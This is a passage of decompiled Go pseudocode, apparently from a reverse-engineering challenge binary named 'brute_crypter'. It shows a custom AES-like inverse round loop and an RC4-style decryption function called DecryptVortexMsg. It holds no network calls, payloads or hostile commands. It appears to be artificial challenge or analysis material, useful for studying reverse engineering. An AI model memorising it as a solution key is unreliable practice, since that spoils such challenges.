    if ( qword_B4FA98 <= v15 )
      runtime.panicIndex(*((unsigned __int8 *)&v32 + k), v13, qword_B4FA98);
    *((_BYTE *)&v32 + k) = *((_BYTE *)off_B4FA90 + v15);
  }
  v16 = v49;
  v17 = v45;
  v18 = v47;
  v19 = 8;
  while ( v19 >= 0 )
  {
    v20 = 16 * (v19 + 1);
    if ( v18 < v20 )
      runtime.panicSliceB(16 * (v19 + 1), v13);
    v21 = v18 - v20;
    v22 = v17 + (v20 & ((__int64)(v20 - v16) >> 63));
    for ( m = 0; m < 16; ++m )
    {
      if ( m >= v21 )
        runtime.panicIndex(m, m, v21);
      *((_BYTE *)&v32 + m) ^= *(_BYTE *)(m + v22);
    }
    v31 = v19;
    main.MixInverseColumns((unsigned __int8 *)&v32, 0x10u);
    main.ShiftRowsRight(&v32, 0x10u);
    for ( n = 0; n < 16; ++n )
    {
      v30 = *((unsigned __int8 *)&v32 + n);
      if ( qword_B4FA98 <= v30 )
        runtime.panicIndex(*((unsigned __int8 *)&v32 + n), v13, qword_B4FA98);
      *((_BYTE *)&v32 + n) = *((_BYTE *)off_B4FA90 + v30);
    }
    v19 = v31 - 1;
    v16 = v49;
    v17 = v45;
    v18 = v47;
  }
  for ( ii = 0; ii < 16; ++ii )
  {
    if ( v41 <= ii )
      runtime.panicIndex(ii, v13, v41);
    v26 = *((unsigned __int8 *)&v32 + ii);
    v17 = v26 ^ (unsigned int)*(unsigned __int8 *)(v39 + ii);
    *((_BYTE *)&v32 + ii) = v26 ^ *(_BYTE *)(v39 + ii);
  }
  result = main.DecryptVortexMsg.func1(&v32, 16, 16, v39, v41, v43, v17);
  for ( jj = 0; jj < 16; ++jj )
  {
    if ( v28 <= jj )
      runtime.panicIndex(jj, v28, v28);
    if ( v36 <= jj )
      runtime.panicIndex(jj, v28, v36);
    *(_BYTE *)(v34 + jj) = *(_BYTE *)(jj + result);
  }
  return result;
}


/* ---- main.DecryptVortexMsg.func1  @ ./brute_crypter.go:617  ---- */
// main.DecryptVortexMsg.func1
__int64 __golang main.DecryptVortexMsg.func1(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  __int64 v7; // rcx
  __int64 i; // rdx
  __int64 v9; // rdx
  unsigned __int64 v10; // rdi
  __int64 v11; // r8
  __int64 v12; // rdi
  __int64 v13; // r9
  __int64 v14; // r10
  unsigned __int64 v15; // rdx
  __int128 v16; // rax
  unsigned __int64 v17; // rax
  __int64 result; // rax
  __int64 v19; // rbx
  __int64 v20; // rsi
  unsigned __int64 v21; // rdi
  __int64 v22; // rsi
  __int64 v23; // r9
  unsigned __int64 v24; // r10
  unsigned __int64 v25; // rdi
  _BYTE v26[264]; // [rsp+28h] [rbp-108h] BYREF
  __int64 v27; // [rsp+138h] [rbp+8h]
  __int64 v28; // [rsp+138h] [rbp+8h]
  __int64 v29; // [rsp+140h] [rbp+10h]
  __int64 v30; // [rsp+140h] [rbp+10h]
  __int64 v31; // [rsp+148h] [rbp+18h]
  __int64 v32; // [rsp+150h] [rbp+20h]
  unsigned __int64 v33; // [rsp+158h] [rbp+28h]
  __int64 v34; // [rsp+160h] [rbp+30h]

  while ( (unsigned __int64)&v26[104] <= *(_QWORD *)(v6 + 16) )
  {
    v28 = a1;
    v30 = a2;
    v31 = a3;
    v32 = a4;
    v33 = a5;
    v34 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v28;
    a2 = v30;
    a3 = v31;
    a4 = v32;
    a5 = v33;
    a6 = v34;
  }
  v7 = a4;
  memset(v26, 0, 256);
  for ( i = 0; i < 256; ++i )
    v26[i] = i;
  v9 = 0;
  v10 = 0;
  while ( v9 < 256 )
  {
    v11 = (unsigned __int8)v26[v9];
    v12 = v11 + v10;
    if ( a5 == 0 )
      runtime.panicdivide(a1);
    v13 = a1;
    v14 = v9;
    v15 = v9 % (__int64)a5;
    if ( v15 >= a5 )
      runtime.panicIndex(v15, a2, a5);
    v16 = *(unsigned __int8 *)(v7 + v15) + v12;
    v17 = v16 - ((v16 + HIBYTE(*((_QWORD *)&v16 + 1))) & 0xFFFFFFFFFFFFFF00LL);
    if ( v17 >= 0x100 )
      runtime.panicIndex(v17, a2, 256);
    v26[v14] = v26[v17];
    v26[v17] = v11;
    v9 = v14 + 1;
    v10 = v17;
    a1 = v13;
  }
  v29 = a2;
  v27 = a1;
  result = runtime.makeslice(&RTYPE_uint8, a2, a2);
  v19 = 0;
  v20 = 0;
  v21 = 0;
  while ( v29 > v19 )
  {
    v22 = v20 - ((((unsigned __int64)((v20 + 1) >> 63) >> 56) + v20 + 1) & 0xFFFFFFFFFFFFFF00LL);
    if ( (unsigned __int64)(v22 + 1) >= 0x100 )
      runtime.panicIndex(v22 + 1, v19, 256);
    v23 = (unsigned __int8)v26[v22 + 1];
    v24 = (__int64)(v23 + v21) % 256;
    if ( v24 >= 0x100 )
      runtime.panicIndex(v24, v19, 256);
    v26[v22 + 1] = v26[v24];
    v26[v24] = v23;
    v25 = (v23 + (unsigned __int8)v26[v22 + 1]) % 256;
    if ( v25 >= 0x100 )
      runtime.panicIndex(v25, v19, 256);
    *(_BYTE *)(result + v19) = *(_BYTE *)(v27 + v19) ^ v26[v25];
    ++v19;
    v20 = v22 + 1;
    v21 = v24;
  }
  return result;
}

